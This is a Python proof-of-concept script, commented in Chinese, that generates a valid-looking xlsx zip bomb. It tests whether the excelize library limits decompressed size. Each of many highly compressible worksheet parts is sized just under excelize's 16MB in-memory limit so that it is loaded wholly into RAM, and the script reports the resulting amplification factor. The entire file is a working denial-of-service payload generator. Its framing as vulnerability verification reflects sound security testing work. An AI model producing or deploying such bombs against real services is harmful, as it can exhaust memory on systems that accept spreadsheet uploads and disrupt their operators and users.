#!/usr/bin/env python3
"""生成用于验证「xlsx 解压体积无上限」的压缩炸弹样本。

结构合法（excelize 可正常打开并列出工作表），但每个 worksheet 部件的
解压尺寸贴近 excelize 的 UnzipXMLSizeLimit（16MB），因此不会被落盘到临时
文件，而是整块读入内存；总计解压体积由 excelize 默认 UnzipSizeLimit
（1000<<24 ≈ 16.8GB）兜底。

用法: python3 make_xlsx_bomb.py [部件数] [每个部件解压MB] [输出路径]
"""
import sys
import zipfile

N_PARTS = int(sys.argv[1]) if len(sys.argv) > 1 else 150
PART_MB = int(sys.argv[2]) if len(sys.argv) > 2 else 14
OUT = sys.argv[3] if len(sys.argv) > 3 else "bomb.xlsx"

CT_HEAD = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
    '<Default Extension="xml" ContentType="application/xml"/>'
    '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
)
CT_SHEET = (
    '<Override PartName="/xl/worksheets/sheet%d.xml" '
    'ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
)
RELS = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
    '</Relationships>'
)
SHEET = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><sheet name="S%d" sheetId="%d" r:id="rId%d"/>'
WB_HEAD = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
    'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets>'
)
WB_REL = (
    '<Relationship Id="rId%d" '
    'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" '
    'Target="worksheets/sheet%d.xml"/>'
)
WS_HEAD = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>'
)
WS_TAIL = '</sheetData></worksheet>'


def sheet_body(target_bytes: int) -> bytes:
    """用可高度压缩的内联字符串填充到 target_bytes 附近。"""
    row = b'<row r="1"><c r="A1" t="inlineStr"><is><t>' + b"A" * 200 + b"</t></is></c></row>"
    n = max(1, target_bytes // len(row))
    return WS_HEAD.encode() + row * n + WS_TAIL.encode()


def main() -> int:
    target = PART_MB * 1024 * 1024
    body = sheet_body(target)
    total = 0
    rels = ''.join(WB_REL % (i + 1, i + 1) for i in range(N_PARTS))
    with zipfile.ZipFile(OUT, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr(
            "[Content_Types].xml",
            CT_HEAD + "".join(CT_SHEET % (i + 1) for i in range(N_PARTS)) + "</Types>",
        )
        z.writestr("_rels/.rels", RELS)
        z.writestr(
            "xl/workbook.xml",
            WB_HEAD + "".join(SHEET % (i + 1, i + 1, i + 1) for i in range(N_PARTS)) + "</sheets></workbook>",
        )
        z.writestr(
            "xl/_rels/workbook.xml.rels",
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            + rels
            + "</Relationships>",
        )
        for i in range(N_PARTS):
            name = "xl/worksheets/sheet%d.xml" % (i + 1)
            z.writestr(name, body)
            total += len(body)
    import os

    size = os.path.getsize(OUT)
    print(f"部件数={N_PARTS} 每部件解压={len(body)/1048576:.1f}MB 总解压={total/1048576:.0f}MB "
          f"压缩后={size/1048576:.2f}MB 放大倍数={total/size:.0f}x")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
